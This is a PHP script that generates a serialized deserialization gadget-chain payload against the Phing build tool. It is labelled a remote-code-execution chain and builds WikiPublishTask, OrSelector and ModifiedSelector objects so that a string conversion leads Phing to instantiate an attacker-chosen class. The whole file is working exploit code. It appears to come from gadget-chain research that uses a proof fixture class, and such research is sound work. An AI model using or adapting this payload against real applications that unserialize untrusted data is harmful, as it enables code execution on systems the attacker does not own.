<?php
/**
 * PHP deserialization-chain payload generator
 * project: phing  chain: rce-f
 * chain: same → OrSelector::__toString` → `BaseSelectorContainer::__toString` loop → `(string) $arr[$i] → Phing.php:1021` ← `ModifiedSelector.php:181
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-f.php > payload.ser
 */

namespace Phing\Task\Ext {
#[\AllowDynamicProperties]
class WikiPublishTask {
    public $project;
    public $location;
    public $description;
    public $target;
    public $taskType;
    public $taskName;
    public $wrapper;
    public $invalid;
    public $replacement;
    public $apiUrl;
    public $apiUser;
    public $apiPassword;
    public $id;
    public $title;
    public $content;
    public $mode;
    public $modeMap;
    public $curl;
    public $apiEditToken;
    public $cookiesFile;
}
}

namespace Phing\Type\Selector {
#[\AllowDynamicProperties]
class OrSelector {
    public $project;
    public $location;
    public $description;
    public $checked;
    public $ref;
    public $errmsg;
    public $cause;
    public $selectorsList;
}

#[\AllowDynamicProperties]
class ModifiedSelector {
    public $project;
    public $location;
    public $description;
    public $checked;
    public $ref;
    public $errmsg;
    public $cause;
    public $parameters;
    public $cacheName;
    public $cacheClass;
    public $algoName;
    public $algorithmClass;
    public $compName;
    public $comparatorClass;
    public $update;
    public $selectDirectories;
    public $cache;
    public $algorithm;
    public $comparator;
    public $delayUpdate;
    public $modified;
    public $isConfigured;
    public $cachefile;
    public $configParameter;
    public $specialParameter;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Phing\\Task\\Ext\\WikiPublishTask'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00target", "\x00*\x00taskType", "\x00*\x00taskName", "\x00*\x00wrapper", "\x00Phing\\Task\x00invalid", "\x00Phing\\Task\x00replacement", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiUrl", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiUser", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiPassword", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00id", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00title", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00content", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00mode", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00modeMap", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00curl", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiEditToken", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00cookiesFile"];
setp($v1, "project", null);
setp($v1, "location", null);
setp($v1, "description", null);
setp($v1, "target", null);
setp($v1, "taskType", null);
setp($v1, "taskName", null);
setp($v1, "wrapper", null);
setp($v1, "invalid", null);
setp($v1, "replacement", null);
setp($v1, "apiUrl", null);
setp($v1, "apiUser", null);
setp($v1, "apiPassword", null);
setp($v1, "id", null);
setp($v1, "title", null);
setp($v1, "content", null);
setp($v1, "mode", "append");
setp($v1, "modeMap", ["overwrite" => "text", "append" => "appendtext", "prepend" => "prependtext"]);
setp($v1, "curl", null);
setp($v1, "apiEditToken", null);
$v24 = (new \ReflectionClass('Phing\\Type\\Selector\\OrSelector'))->newInstanceWithoutConstructor();
$v24->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00checked", "\x00Phing\\Type\\DataType\x00ref", "\x00Phing\\Type\\Selector\\BaseSelector\x00errmsg", "\x00Phing\\Type\\Selector\\BaseSelector\x00cause", "\x00*\x00selectorsList"];
setp($v24, "project", null);
setp($v24, "location", null);
setp($v24, "description", null);
setp($v24, "checked", true);
setp($v24, "ref", null);
setp($v24, "errmsg", null);
setp($v24, "cause", null);
$v33 = (new \ReflectionClass('Phing\\Type\\Selector\\ModifiedSelector'))->newInstanceWithoutConstructor();
$v33->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00checked", "\x00Phing\\Type\\DataType\x00ref", "\x00Phing\\Type\\Selector\\BaseSelector\x00errmsg", "\x00Phing\\Type\\Selector\\BaseSelector\x00cause", "\x00*\x00parameters", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cacheName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cacheClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algoName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algorithmClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00compName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00comparatorClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00update", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00selectDirectories", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cache", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algorithm", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00comparator", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00delayUpdate", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00modified", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00isConfigured", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cachefile", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00configParameter", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00specialParameter"];
setp($v33, "project", null);
setp($v33, "location", null);
setp($v33, "description", null);
setp($v33, "checked", true);
setp($v33, "ref", null);
setp($v33, "errmsg", null);
setp($v33, "cause", null);
setp($v33, "parameters", null);
setp($v33, "cacheName", "propertyfile");
setp($v33, "cacheClass", null);
setp($v33, "algoName", null);
setp($v33, "algorithmClass", "exh\\proof\\rceffixture");
setp($v33, "compName", "equal");
setp($v33, "comparatorClass", null);
setp($v33, "update", true);
setp($v33, "selectDirectories", true);
setp($v33, "cache", null);
setp($v33, "algorithm", null);
setp($v33, "comparator", null);
setp($v33, "delayUpdate", true);
setp($v33, "modified", 0);
setp($v33, "isConfigured", false);
setp($v33, "cachefile", null);
setp($v33, "configParameter", []);
setp($v33, "specialParameter", []);
setp($v24, "selectorsList", [0 => $v33]);
setp($v1, "cookiesFile", $v24);

echo hunt_ws($v1);
}
